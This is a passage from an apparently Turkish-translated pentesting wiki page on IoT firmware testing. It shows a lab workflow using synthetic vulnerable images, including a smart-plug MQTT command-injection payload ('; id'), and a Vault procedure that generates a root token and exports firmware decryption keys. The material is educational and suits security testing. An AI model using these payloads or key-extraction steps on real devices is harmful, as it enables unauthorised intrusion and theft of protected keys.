[IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench), her imajda bir cihaz profili ve bir güvenlik açığı bulunan sentetik Yocto `qemuarm64` imajları ve karşılaştırma için düzeltilmiş eşlerini sunar.<sup>[[16]](#references)</sup> Bunlar laboratuvar imajlarıdır, **üretici yazılımı değildir**: radyodan türetilen bazı durumlarda radyo emüle edilmek yerine uygulama çerçeveleri MQTT veya TCP üzerinden taşınır.<sup>[[17]](#references)</sup> Bunları yalnızca yalıtılmış, geçici bir ortamda çalıştırın; yönlendirilen bağlantı noktalarını güvenilmeyen ağlara açmayın.<sup>[[16]](#references)</sup>

Bir açıktan yararlanmayı regresyon testine tabi tutmak için bir imaj ve onun `-fixed` eşini oluşturun, bunları **sırayla** başlatın, ve her birine aynı girdiyi gönderin.<sup>[[17]](#references)[[18]](#references)</sup> Düzeltilmiş eş, cihazı ve hizmeti korurken hedeflenen güvenlik açığını giderir.<sup>[[18]](#references)</sup> `--only-fixed` yalnızca düzeltilmiş imajları seçer, ve `--firmware` derlemeyi tam olarak belirtilen bir kimlikle sınırlar.<sup>[[19]](#references)</sup> Docker Compose, Yocto imajını oluşturur; ana makinede başlatmak için QEMU ve `zstd` ya da Linux Docker ana makinesinde `scripts/run-qemu-docker.sh` gerekir.<sup>[[16]](#references)</sup>

Örneğin, kıyaslama deposunun kök dizininden akıllı priz MQTT bakımındaki [komut enjeksiyonu](../../pentesting-web/command-injection.md) örneğini karşılaştırın.<sup>[[17]](#references)</sup> Bir terminalde savunmasız imajı başlatın, ardından diğerinde istemciyi çalıştırın; düzeltilmiş imajı başlatmadan önce QEMU'yu durdurun ve aynı istemci isteğini yineleyin.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> İstemci, ana makineye yönlendirilen MQTT `1883` bağlantı noktasını kullanır; savunmasız yanıt `uid=0(root)` içerirken düzeltilmiş imaj, enjekte edilen `id` komutunu çalıştırmamalıdır.<sup>[[17]](#references)[[18]](#references)</sup> Bu, yalnızca statik bir bulguyu değil, açığın etkisini sınar.

```bash
FIRMWARE=smartplug-cwe078-os-command-injection docker compose run --rm yocto
./scripts/build-all.sh --only-fixed --firmware smartplug-cwe078-os-command-injection-fixed
FIRMWARE=smartplug-cwe078-os-command-injection ./scripts/run-qemu.sh
# In a second terminal while the guest is running:
python3 scripts/exploit-mqtt-maintenance.py smartplug relay-schedule 'weekday-18:00; id'
# Stop the first guest, then boot the twin and repeat the client command.
FIRMWARE=smartplug-cwe078-os-command-injection-fixed ./scripts/run-qemu.sh
```

Diğer imaj kimlikleri ve protokole özgü test istemcileri için kıyaslamanın cihaz yükü kılavuzuna bakın. Sentetik PLC örneği, konuk Modbus/TCP `502` bağlantı noktasını ana makinedeki `1502` bağlantı noktasına yönlendirir; temel protokoller [Modbus](../../network-services-pentesting/pentesting-modbus.md) ve [MQTT](../../network-services-pentesting/1883-pentesting-mqtt-mosquitto.md) sayfalarında ele alınır.<sup>[[17]](#references)</sup>

## <span class="translation-source-anchor" id="recovering-firmware-decryption-keys-from-embedded-kmsvault-state"></span>Gömülü KMS/Vault durumundan donanım yazılımı şifre çözme anahtarlarını kurtarma

Bir güncelleme görüntüsü küçük miktarda açık metin meta verisini büyük, yüksek entropili bir veri bloğuyla birleştiriyorsa herhangi bir kaba kuvvet denemesi yapmadan önce kapsayıcı triyajı yapın:<sup>[[1]](#references)</sup>

- Başlıkları, ofsetleri ve satır sınırlarını `hexdump`, `xxd`, `strings -tx`, `base64 -d` ve `binwalk -E` ile dökümleyin.
- `Salted__` genellikle OpenSSL `enc` biçimini belirtir: sonraki 8 bayt tuzdur, kalan baytlar ise şifreli metindir.
- Tam olarak `256` bayta çözümlenen bir Base64 alanı, rastgele bir aygıt yazılımı parolasını/oturum anahtarını sarmalayan bir RSA-2048 şifreli metniyle karşı karşıya olduğunuza dair güçlü bir ipucudur.
- Aynı dosyadaki ayrık PGP materyali çoğu zaman yalnızca özgünlüğü korur; gizlilik mekanizması olduğunu varsaymayın.

Statik anahtar araması (`grep`, `strings`, PEM/PGP aramaları) sonuç vermezse yalnızca özel anahtarları aramak yerine **çalışma anındaki şifre çözme yolunu** tersine mühendislikle inceleyin:

- Güncelleyici/yönetim ikilisini kaynak koda dönüştürün ve şifrelenmiş blob'u kimin okuduğunu, hangi yardımcı programın/API'nin açtığını ve hangi mantıksal anahtar adını istediğini izleyin.
- Çıkarılan kök dosya sisteminde KMS durumunu (`vault/`, `transit/`, `pkcs11`, `keystore`, `sealed-secrets`) ve birim dosyalarıyla başlatma betiklerini arayın.
- Düz metin hâlindeki `vault operator unseal ...` komutlarını, kurtarma anahtarlarını, önyükleme belirteçlerini veya yerel KMS otomatik açma betiklerini özel anahtar materyaliyle eşdeğer kabul edin.

Aygıt orijinal Vault ikilisini ve depolama arka ucunu içeriyorsa, bu ortamı yeniden çalıştırmak genellikle Vault'un iç işleyişini yeniden uygulamaktan daha kolaydır:

```bash
vault server -config=/tmp/vault.hcl
vault operator unseal <share1>
vault operator unseal <share2>
vault operator unseal <share3>

OTP=$(vault operator generate-root -generate-otp)
INIT=$(vault operator generate-root -init -otp="$OTP" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
NONCE=$(printf '%s\n' "$INIT" | awk '/Nonce/ {print $2}')
vault operator generate-root -nonce="$NONCE" "<share1>"
vault operator generate-root -nonce="$NONCE" "<share2>"
FINAL=$(vault operator generate-root -nonce="$NONCE" "<share3>" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
TOKEN=$(vault operator generate-root -decode="$(printf '%s\n' "$FINAL" | awk '/Root Token/ {print $3}')" -otp="$OTP")
```

Klonlanmış KMS üzerinde root erişimiyle:

- Transit anahtarlarını yalnızca yalıtılmış klonun içinde dışa aktarılabilir hâle getirin: `vault write transit/keys/<name>/config exportable=true`
- Açma anahtarını dışa aktarın: `vault read transit/export/encryption-key/<name>`
- Kurtarılan RSA anahtarını, KMS'nin kullandığı tam dolgu/karma algoritması çiftiyle deneyin. PKCS#1 v1.5 ile şifre çözmenin başarısız olması ve varsayılan OAEP şifre çözmenin başarısız olması, anahtarın yanlış olduğunu **kanıtlamaz** ; Vault destekli birçok akış SHA-256 ile OAEP kullanırken yaygın kütüphaneler varsayılan olarak SHA-1 kullanır.
- Yük `Salted__` ile başlıyorsa, AES-CBC şifre çözmeyi denemeden önce üreticinin OpenSSL KDF'sini (`EVP_BytesToKey`; eski aygıtlarda genellikle MD5) aynen uygulayın.

Bu, "şifrelenmiş aygıt yazılımı" sorununu daha genel bir probleme dönüştürür: **önce aygıt tarafındaki çalışma anahtarlarını kurtarın, ardından açma + KDF parametrelerini çevrimdışı olarak aynen uygulayın**.

## <span class="translation-source-anchor" id="training-and-certifications"></span>Eğitim ve Sertifikalar

- [https://www.attify-store.com/products/offensive-iot-exploitation](https://www.attify-store.com/products/offensive-iot-exploitation)

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Claude ile Aygıt Yazılımı Kırma: Üst Düzey Beceri, Başlangıç Düzeyinde Özerklik](https://bishopfox.com/blog/cracking-firmware-with-claude-senior-level-skill-junior-level-autonomy)
- [2] [Aygıt Yazılımı Güvenlik Testi Metodolojisi](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [3] [Uygulamalı IoT Saldırıları: Nesnelerin İnternetine Saldırmak İçin Kesin Kılavuz](https://www.amazon.co.uk/Practical-IoT-Hacking-F-Chantzis/dp/1718500904)
- [4] [Terk edilmiş donanımdaki sıfır gün açıklarından yararlanma – Trail of Bits blogu](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [5] [20 Dolarlık Akıllı Bir Cihaz Bana Evinize Erişim Sağladı](https://bishopfox.com/blog/how-a-20-smart-device-gave-me-access-to-your-home)
- [6] [Şimdi Görüyorsun: Artık Ele Geçirildin](https://labs.taszk.io/articles/post/nowyouseemi/)
- [7] [Synacktiv - Tesla Wall Connector'a şarj portu bağlantı noktasından saldırmak - Bölüm 2: eski sürüme düşürme korumasını aşmak](https://www.synacktiv.com/en/publications/exploiting-the-tesla-wall-connector-from-its-charge-port-connector-part-2-bypassing)
- [8] [Işığı Yak: Philips Hue Bridge'in Kablosuz Güncelleme Üzerinden Ele Geçirilmesi](https://www.synacktiv.com/en/publications/make-it-blink-over-the-air-exploitation-of-the-philips-hue-bridge.html)
- [9] [QEMU’da ROOT Tesla OS Bölüm 1: Paketi Açma](https://cn0xroot.wordpress.com/2026/09/19/root-tesla-os-on-qemu-part-1-unpacking)
- [10] [Linux çekirdeği belgeleri - dm-linear](https://docs.kernel.org/admin-guide/device-mapper/linear.html)
- [11] [QEMU’da ROOT Tesla OS Bölüm 2: Hata Ayıklama ve Düzeltme](https://cn0xroot.wordpress.com/2026/09/20/root_tesla_os_on_qemu_part_2_debugging_fixing)
- [12] [Dell BIOS Parolaları: Zayıf XOR Şifrelemesi SPI Flash’tan Kurtarmaya Olanak Tanıyor (CVE-2026-40639)](https://mdsec.co.uk/2026/07/dell-bios-passwords-weak-xor-encryption-allows-recovery-from-spi-flash-cve-2026-40639)
- [13] [R3n5k1/dellpwn - Dell BIOS parolası kurtarma araçları](https://github.com/R3n5k1/dellpwn)
- [14] [VoidStar Security — Donanım Korsanlığı Pratiği Bölüm 2](https://voidstarsec.com/blog/brushing-up-part-2)
- [15] [Cypherock Donanım Cüzdanını Nasıl ve Neden Hackledik: Tüm Hikâye](https://www.darknavy.org/blog/how_and_why_we_hacked_cypherock_hardware_wallet_the_full_story/)
- [16] [IoTPwnBench README dosyası](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench)
- [17] [IoTPwnBench yerel cihaz senaryoları ve yükleri](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/device-payloads.md)
- [18] [IoTPwnBench düzeltilmiş ikizler ve ürün yazılımı oluşturma kılavuzu](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/adding-a-firmware.md)
- [19] [IoTPwnBench derleme seçici betiği](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/scripts/build-all.sh)
- [20] [My Arcade Contra Cep Oyuncusu'nu Hackleme - Bölüm II](https://trustedsec.com/blog/hacking-the-my-arcade-contra-pocket-player-part-ii)

{{#include ../../banners/hacktricks-training.md}}
